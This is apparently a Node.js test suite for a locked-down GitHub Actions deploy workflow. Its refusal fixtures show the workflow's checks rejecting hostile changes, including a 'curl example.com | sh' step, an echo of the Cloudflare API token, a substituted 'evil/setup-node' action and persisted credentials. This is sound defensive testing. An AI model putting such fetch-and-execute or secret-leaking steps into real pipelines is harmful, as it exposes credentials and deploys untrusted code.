// Card C2 (DESIGN-deploy-boundary.md): the deploy workflow's shape, its two copies, its pins, CODEOWNERS, and the
// behaviour of the workflow's own checks, run here in bash exactly as written. Each refusal fixture changes the
// reviewed copy in one way and must be refused.
import { test } from 'node:test';
import assert from 'node:assert/strict';
import { readFileSync, writeFileSync, mkdtempSync, mkdirSync, symlinkSync, rmSync, readdirSync } from 'node:fs';
import { tmpdir } from 'node:os';
import { join, dirname } from 'node:path';
import { spawnSync } from 'node:child_process';
import { checkWorkflow, checkPins, checkCopies, checkRepo, stepsOf, STAGING, LIVE, DEPLOY_SET } from '../scripts/check-workflow.mjs';

const root = new URL('../', import.meta.url).pathname;
const TEXT = readFileSync(join(root, STAGING), 'utf8');
const PKG = { 'package.json': readFileSync(join(root, 'package.json')), 'package-lock.json': readFileSync(join(root, 'package-lock.json')) };
const S = stepsOf(TEXT);
const ser = (o) => JSON.stringify(o, null, 2) + '\n';
const mutate = (fn) => { const o = JSON.parse(TEXT); fn(o); return ser(o); };
const steps = (o) => o.jobs.deploy.steps;
const bash = (script, cwd, env = {}) => spawnSync('bash', ['-c', script], { cwd, env: { PATH: process.env.PATH, ...env }, encoding: 'utf8' });
const tmp = () => mkdtempSync(join(tmpdir(), 'share-wf-'));
const put = (dir, f, body) => { mkdirSync(dirname(join(dir, f)), { recursive: true }); writeFileSync(join(dir, f), body); };
const git = (dir, ...a) => spawnSync('git', ['-c', 'user.name=t', '-c', 'user.email=t@t', ...a], { cwd: dir, encoding: 'utf8' });

test('CODEOWNERS makes benculbert the owner of every path', () => {
  assert.equal(readFileSync(join(root, '.github/CODEOWNERS'), 'utf8'), '* @benculbert\n');
});

test('the repo passes: reviewed copy present, shape, pins of the committed package files, live copy identical if present', () => {
  assert.deepEqual(checkRepo(root, { pendingLive: true }), []);
  assert.deepEqual(checkWorkflow(TEXT), []);
  assert.deepEqual(checkPins(TEXT, PKG), []);
});

test('copies: the live workflow must be byte-identical to the reviewed copy, and the only workflow', () => {
  const b = Buffer.from(TEXT);
  assert.deepEqual(checkCopies({ staging: b, live: undefined, workflowFiles: [] }), []);
  assert.deepEqual(checkCopies({ staging: b, live: Buffer.from(TEXT), workflowFiles: ['deploy.yml'] }), []);
  assert.notDeepEqual(checkCopies({ staging: b, live: Buffer.from(TEXT.trimEnd()), workflowFiles: ['deploy.yml'] }), []);
  assert.notDeepEqual(checkCopies({ staging: b, live: Buffer.from(TEXT.replace('“', '"').replace('"deploy"', '“deploy”')), workflowFiles: ['deploy.yml'] }), []);
  assert.notDeepEqual(checkCopies({ staging: b, live: b, workflowFiles: ['deploy.yml', 'other.yml'] }), []);
  assert.notDeepEqual(checkCopies({ staging: undefined, live: b, workflowFiles: ['deploy.yml'] }), []);
});

test('pins: a changed lockfile or package.json is refused until the workflow pins it', () => {
  assert.notDeepEqual(checkPins(TEXT, { ...PKG, 'package-lock.json': Buffer.concat([PKG['package-lock.json'], Buffer.from(' ')]) }), []);
  assert.notDeepEqual(checkPins(TEXT, { ...PKG, 'package.json': Buffer.from('{}\n') }), []);
});

const CASES = {
  'YAML that is not JSON': 'on: push\njobs: {}\n',
  'a duplicate key': TEXT.replace('"name": "deploy",', '"name": "deploy",\n  "name": "x",'),
  'hand formatting': TEXT.replace('"permissions": {},', '"permissions":{},'),
  'a pull_request trigger': mutate((o) => { o.on.pull_request = {}; }),
  'pull_request_target': mutate((o) => { o.on = { pull_request_target: {} }; }),
  'workflow_dispatch': mutate((o) => { o.on.workflow_dispatch = {}; }),
  'another branch': mutate((o) => { o.on.push.branches.push('dev'); }),
  'tags trigger': mutate((o) => { o.on.push.tags = ['*']; }),
  'write permissions': mutate((o) => { o.permissions = { contents: 'write' }; }),
  'job id-token': mutate((o) => { o.jobs.deploy.permissions['id-token'] = 'write'; }),
  'a second job': mutate((o) => { o.jobs.test = { 'runs-on': 'ubuntu-24.04', steps: [] }; }),
  'a self-hosted runner': mutate((o) => { o.jobs.deploy['runs-on'] = 'self-hosted'; }),
  'no environment': mutate((o) => { delete o.jobs.deploy.environment; }),
  'another environment': mutate((o) => { o.jobs.deploy.environment = 'dev'; }),
  'cancel in progress': mutate((o) => { o.concurrency['cancel-in-progress'] = true; }),
  'an unpinned action': mutate((o) => { steps(o)[0].uses = 'actions/checkout@v4'; }),
  'another action': mutate((o) => { steps(o)[3].uses = 'evil/setup-node@49933ea5288caeca8642d1e84afbd3f7d6820020'; }),
  'a cache': mutate((o) => { steps(o)[3].with = { cache: 'npm' }; }),
  'checkout of a branch': mutate((o) => { steps(o)[0].with.ref = 'main'; }),
  'persisted credentials': mutate((o) => { steps(o)[0].with['persist-credentials'] = true; }),
  'a full checkout': mutate((o) => { delete steps(o)[0].with['sparse-checkout']; }),
  'a wider sparse set': mutate((o) => { steps(o)[0].with['sparse-checkout'] += '/scripts/*.mjs\n'; }),
  'cone mode': mutate((o) => { steps(o)[0].with['sparse-checkout-cone-mode'] = true; }),
  'no file-set check': mutate((o) => { steps(o)[1].run = steps(o)[1].run.split('\n').filter((l) => !l.includes('outside the deploy set')).join('\n'); }),
  'no self-comparison': mutate((o) => { steps(o)[1].run = steps(o)[1].run.split('\n').filter((l) => !l.startsWith('cmp')).join('\n'); }),
  'no pins': mutate((o) => { steps(o)[2].run = 'true'; }),
  'install scripts allowed': mutate((o) => { steps(o)[4].run = 'npm ci'; }),
  'repository code run': mutate((o) => { steps(o)[6].run += '\nnode scripts/render-wrangler.mjs'; }),
  'npm run': mutate((o) => { steps(o)[4].run = 'npm ci --ignore-scripts --no-audit --no-fund && npm run build'; }),
  'the secret in an earlier step': mutate((o) => { steps(o)[4].env = { T: '${{ secrets.CLOUDFLARE_API_TOKEN }}' }; }),
  'the secret twice': mutate((o) => { steps(o)[8].run += '\necho ${{ secrets.CLOUDFLARE_API_TOKEN }}'; }),
  'the workflow token': mutate((o) => { steps(o)[4].env = { T: '${{ github.token }}' }; }),
  'an unmapped config input': mutate((o) => { delete steps(o)[6].env.CF_ACCOUNT_ID; }),
  // Identifiers reach the job only as masked secrets: GitHub prints env values of vars in the public run log (2026-11-29).
  'the account id from vars (unmasked in the public log)': mutate((o) => { steps(o)[6].env.CF_ACCOUNT_ID = '${{ vars.CF_ACCOUNT_ID }}'; }),
  'the dashboard name from vars (unmasked in the public log)': mutate((o) => { steps(o)[6].env.DASHBOARD_WORKER_NAME = '${{ vars.DASHBOARD_WORKER_NAME }}'; }),
  'an identifier secret outside the configs step': mutate((o) => { steps(o)[8].env.X = '${{ secrets.CF_ACCOUNT_ID }}'; delete steps(o)[8].env.WRANGLER_LOG; }),
  'the gate without the NUL-byte refusal': mutate((o) => { steps(o)[5].run = steps(o)[5].run.split('\n').filter((l) => !l.includes('holds a NUL byte')).join('\n'); }),
  'the gate whose curl failure is not fatal': mutate((o) => { steps(o)[5].run = steps(o)[5].run.replace('|| { rm -f "$f"; exit 1; }', '|| rm -f "$f"'); }),
  'the gate without the unique-member-name refusal': mutate((o) => { steps(o)[5].run = steps(o)[5].run.split('\n').filter((l) => !l.includes('unique member names')).join('\n'); }),
  'the gate running Python without isolation': mutate((o) => { steps(o)[5].run = steps(o)[5].run.replace('python3 -I -S -c', 'python3 -c'); }),
  'the gate whose duplicate check never fails': mutate((o) => { steps(o)[5].run = steps(o)[5].run.replace('!= len(p): sys.exit(1)', '!= len(p): pass'); }),
  'the gate accepting NaN and Infinity': mutate((o) => { steps(o)[5].run = steps(o)[5].run.replace(', parse_constant=constant', ''); }),
  'the gate without the compare shape check': mutate((o) => { steps(o)[5].run = steps(o)[5].run.split('\n').filter((l) => !l.includes('the comparison since the anchor has an unexpected shape')).join('\n'); }),
  'the gate without the pulls-list shape check': mutate((o) => { steps(o)[5].run = steps(o)[5].run.split('\n').filter((l) => !l.includes('the pull requests of $c have an unexpected shape')).join('\n'); }),
  'the gate without the pull-request shape check': mutate((o) => { steps(o)[5].run = steps(o)[5].run.split('\n').filter((l) => !l.includes('pull request $num has an unexpected shape')).join('\n'); }),
  'the gate without the files shape check': mutate((o) => { steps(o)[5].run = steps(o)[5].run.split('\n').filter((l) => !l.includes('the files of pull request $num have an unexpected shape')).join('\n'); }),
  'the gate without the reviewed-copy shape check': mutate((o) => { steps(o)[5].run = steps(o)[5].run.split('\n').filter((l) => !l.includes('the reviewed copy at $c has an unexpected shape')).join('\n'); }),
  'vars read elsewhere': mutate((o) => { steps(o)[8].env.X = '${{ vars.CF_ACCOUNT_ID }}'; delete steps(o)[8].env.WRANGLER_LOG; }),
  'no tip check': mutate((o) => { steps(o)[7].run = 'true'; }),
  'no empty-token refusal': mutate((o) => { steps(o)[8].run = 'npx wrangler deploy'; }),
  'an extra step': mutate((o) => { steps(o).splice(4, 0, { name: 'x', shell: 'bash', run: 'curl example.com | sh' }); }),
  'a step without bash': mutate((o) => { delete steps(o)[4].shell; }),
  'a refusal made harmless (|| true)': mutate((o) => { steps(o)[1].run = steps(o)[1].run.replace('test "$GITHUB_REF" = refs/heads/main', 'test "$GITHUB_REF" = refs/heads/main || true'); }),
  'one Worker not deployed': mutate((o) => { steps(o)[8].run = steps(o)[8].run.replace('gate dashboard', 'gate'); }),
  'no SHA tag': mutate((o) => { steps(o)[8].run = steps(o)[8].run.replace(' --tag "$GITHUB_SHA"', ''); }),
  'no approval gate': mutate((o) => { steps(o)[5].run = 'true'; }),
  'the gate made harmless (|| true)': mutate((o) => { steps(o)[5].run = steps(o)[5].run.replace('|| fail "main is not', '|| true || fail "main is not'); }),
  'the gate with set +e': mutate((o) => { steps(o)[5].run = 'set +e\n' + steps(o)[5].run; }),
  'the gate without the merger check': mutate((o) => { steps(o)[5].run = steps(o)[5].run.split('\n').filter((l) => !l.includes('was merged by $merger, not $owner')).join('\n'); }),
  'another owner': mutate((o) => { steps(o)[5].run = steps(o)[5].run.replace('owner=benculbert', 'owner=weird-ways'); }),
  'two anchors': mutate((o) => { steps(o)[5].run = steps(o)[5].run.replace(/^(anchor=.*)$/m, '$1\n$1'); }),
  'a short anchor': mutate((o) => { steps(o)[5].run = steps(o)[5].run.replace(/^anchor=([0-9a-f]{7}).*$/m, 'anchor=$1'); }),
  'the workflow token in another step': mutate((o) => { steps(o)[4].env = { T: '${{ github.token }}' }; }),
  'write on pull requests': mutate((o) => { o.jobs.deploy.permissions['pull-requests'] = 'write'; }),
  'no pull-request read': mutate((o) => { delete o.jobs.deploy.permissions['pull-requests']; }),
  'a step key outside the allowlist': mutate((o) => { steps(o)[4]['continue-on-error'] = true; }),
  'setup-node back (it downloads Node on a cache miss)': mutate((o) => { steps(o)[3] = { name: 'n', uses: 'actions/setup-node@49933ea5288caeca8642d1e84afbd3f7d6820020', with: { 'node-version': '22.23.4' } }; }),
  'a Node download in the node step': mutate((o) => { steps(o)[3].run += '\ncurl -fsSL https://nodejs.org/dist/v22.23.4/node-v22.23.4-linux-x64.tar.xz | tar xJ'; }),
  'Node not from the runner tool cache': mutate((o) => { steps(o)[3].run = steps(o)[3].run.replaceAll('/opt/hostedtoolcache/node/22.', '/tmp/node/22.'); }),
  'no minimum Node version': mutate((o) => { steps(o)[3].run = steps(o)[3].run.split('\n').filter((l) => !l.includes('older than 22.5')).join('\n'); }),
  'the gate without the review-shape check': mutate((o) => { steps(o)[5].run = steps(o)[5].run.split('\n').filter((l) => !l.includes('a review of unexpected shape')).join('\n'); }),
};
for (const [name, text] of Object.entries(CASES)) {
  test(`refused: ${name}`, () => { assert.notDeepEqual(checkWorkflow(text), [], name); });
}

// A repo holding the allowed set and some files that must never reach the deploy job.
function repoWithSparseCheckout() {
  const d = tmp();
  for (const f of ['package.json', 'package-lock.json']) put(d, f, PKG[f]);
  put(d, 'src/a.mjs', 'export default 1;\n'); put(d, STAGING, TEXT); put(d, LIVE, TEXT);
  for (const f of ['src/sub/b.mjs', 'src/.env', '.npmrc', '.env', 'README.md', 'scripts/x.mjs', '.github/workflows/other.yml', 'deploy/out/gate.json'])
    put(d, f, 'x\n');
  git(d, 'init', '-q'); git(d, 'add', '-A', '-f'); git(d, 'commit', '-qm', 'x');
  const r = spawnSync('git', ['sparse-checkout', 'set', '--no-cone', '--stdin'], { cwd: d, input: DEPLOY_SET.join('\n') + '\n', encoding: 'utf8' });
  assert.equal(r.status, 0, r.stderr);
  // A stand-in for `git ls-remote` (the tip check), so the test needs no network: it prints TEST_TIP.
  const bin = mkdtempSync(join(tmpdir(), 'share-wf-bin-'));
  put(bin, 'git', `#!/bin/sh\nif [ "$1" = ls-remote ]; then printf '%s\\trefs/heads/main\\n' "$TEST_TIP"; exit 0; fi\nexec ${spawnSync('sh', ['-c', 'command -v git'], { encoding: 'utf8' }).stdout.trim()} "$@"\n`);
  spawnSync('chmod', ['+x', join(bin, 'git')]);
  const sha = git(d, 'rev-parse', 'HEAD').stdout.trim();
  return { d, env: { PATH: `${bin}:${process.env.PATH}`, GITHUB_REF: 'refs/heads/main', GITHUB_SHA: sha, TEST_TIP: sha, GITHUB_REPOSITORY: 'o/r' } };
}
const files = (d) => bash("find . -path ./.git -prune -o ! -type d -print | sort", d).stdout.trim().split('\n');

test('the sparse set materializes exactly the deploy file set, and step 2 passes on it', () => {
  const { d, env } = repoWithSparseCheckout();
  assert.deepEqual(files(d), ['./.github/workflows/deploy.yml', './deploy/workflow/deploy.yml', './package-lock.json', './package.json', './src/a.mjs']);
  const r = bash(S.refuse.run, d, env);
  assert.equal(r.status, 0, r.stdout + r.stderr);
  rmSync(d, { recursive: true });
});

test('step 2 refuses: another ref, another commit, a stale tip, an extra file, a link, a nested file, a differing or missing live workflow', () => {
  const cases = [
    ['another ref', (d, e) => ({ ...e, GITHUB_REF: 'refs/heads/dev' })],
    ['another commit', (d, e) => ({ ...e, GITHUB_SHA: '0'.repeat(40) })],
    ['no longer the tip of main', (d, e) => ({ ...e, TEST_TIP: '1'.repeat(40) })],
    ['an .npmrc', (d, e) => { put(d, '.npmrc', 'x\n'); return e; }],
    ['a .env', (d, e) => { put(d, 'src/.env', 'x\n'); return e; }],
    ['a nested module', (d, e) => { put(d, 'src/sub/b.mjs', 'x\n'); return e; }],
    ['a link', (d, e) => { symlinkSync('/etc/hostname', join(d, 'src/l.mjs')); return e; }],
    ['a differing live workflow', (d, e) => { put(d, LIVE, TEXT.replace('15', '16')); return e; }],
    ['a live workflow without its last newline', (d, e) => { put(d, LIVE, TEXT.trimEnd()); return e; }],
    ['no live workflow', (d, e) => { rmSync(join(d, LIVE)); return e; }],
  ];
  for (const [name, change] of cases) {
    const { d, env } = repoWithSparseCheckout();
    const r = bash(S.refuse.run, d, change(d, env));
    assert.notEqual(r.status, 0, name);
    rmSync(d, { recursive: true });
  }
});

test('step 3 passes on the committed package files and refuses any change to either', () => {
  const d = tmp();
  for (const f of Object.keys(PKG)) put(d, f, PKG[f]);
  assert.equal(bash(S.pins.run, d).status, 0);
  put(d, 'package-lock.json', Buffer.concat([PKG['package-lock.json'], Buffer.from('\n')]));
  assert.notEqual(bash(S.pins.run, d).status, 0);
  put(d, 'package-lock.json', PKG['package-lock.json']); put(d, 'package.json', PKG['package.json'].toString().replace('4.160.1', '4.160.2'));
  assert.notEqual(bash(S.pins.run, d).status, 0);
  rmSync(d, { recursive: true });
});

// Fake values of the right shapes, built in code so no id-shaped literal is committed (history scan rule e).
const ENV = { CF_ACCOUNT_ID: '0'.repeat(32), GATE_WORKER_NAME: 'test-gate', DASHBOARD_WORKER_NAME: 'test-dash' };
const INERT = (name) => ({ name, main: '../../src/inert.mjs', account_id: ENV.CF_ACCOUNT_ID, compatibility_date: '2026-11-01',
  workers_dev: true, preview_urls: false, observability: { enabled: false }, logpush: false });

test('step 7 writes exactly the two inert configs: no bindings, no routes, no vars, no preview URLs', () => {
  const d = tmp();
  const r = bash(S.configs.run, d, ENV);
  assert.equal(r.status, 0, r.stderr);
  assert.deepEqual(readdirSync(join(d, 'deploy/out')).sort(), ['dashboard.json', 'gate.json']);
  assert.deepEqual(JSON.parse(readFileSync(join(d, 'deploy/out/gate.json'), 'utf8')), INERT('test-gate'));
  assert.deepEqual(JSON.parse(readFileSync(join(d, 'deploy/out/dashboard.json'), 'utf8')), INERT('test-dash'));
  rmSync(d, { recursive: true });
});

test('step 7 refuses missing, empty, malformed and equal values, and never prints a value', () => {
  const bad = [
    ['CF_ACCOUNT_ID', ''], ['CF_ACCOUNT_ID', 'ABCDEF'.padEnd(32, '0')], ['CF_ACCOUNT_ID', '0'.repeat(31)],
    ['CF_ACCOUNT_ID', `${'0'.repeat(32)}\nx`], ['GATE_WORKER_NAME', 'Gate'], ['GATE_WORKER_NAME', ''],
    ['DASHBOARD_WORKER_NAME', 'x"y'], ['DASHBOARD_WORKER_NAME', 'a'.repeat(64)], ['DASHBOARD_WORKER_NAME', 'test-gate'],
  ];
  for (const [k, v] of bad) {
    const d = tmp();
    const r = bash(S.configs.run, d, { ...ENV, [k]: v });
    assert.notEqual(r.status, 0, `${k}=${JSON.stringify(v)}`);
    if (v.length > 3) assert.equal((r.stdout + r.stderr).includes(v), false, `${k} echoed`);
    rmSync(d, { recursive: true });
  }
  const d = tmp();
  const env = { ...ENV }; delete env.GATE_WORKER_NAME;
  assert.notEqual(bash(S.configs.run, d, env).status, 0, 'unset');
  rmSync(d, { recursive: true });
});

test('step 9 refuses an empty token before running wrangler', () => {
  const d = tmp();
  put(d, 'bin/npx', '#!/bin/sh\necho RAN >&2\nexit 0\n');
  spawnSync('chmod', ['+x', join(d, 'bin/npx')]);
  const r = spawnSync('bash', ['-c', S.deploy.run], { cwd: d, env: { PATH: `${join(d, 'bin')}:${process.env.PATH}`, CLOUDFLARE_API_TOKEN: '', GITHUB_SHA: 'x' }, encoding: 'utf8' });
  assert.notEqual(r.status, 0);
  assert.match(r.stdout, /deploy token not set/);
  assert.equal(r.stderr.includes('RAN'), false);
  rmSync(d, { recursive: true });
});

test('step 8 refuses a commit that is no longer the tip, and passes when it is', () => {
  const { d, env } = repoWithSparseCheckout();
  assert.equal(bash(S.tip.run, d, env).status, 0);
  const r = bash(S.tip.run, d, { ...env, TEST_TIP: '1'.repeat(40) });
  assert.notEqual(r.status, 0); assert.match(r.stdout, /no longer the tip of main/);
  rmSync(d, { recursive: true });
});
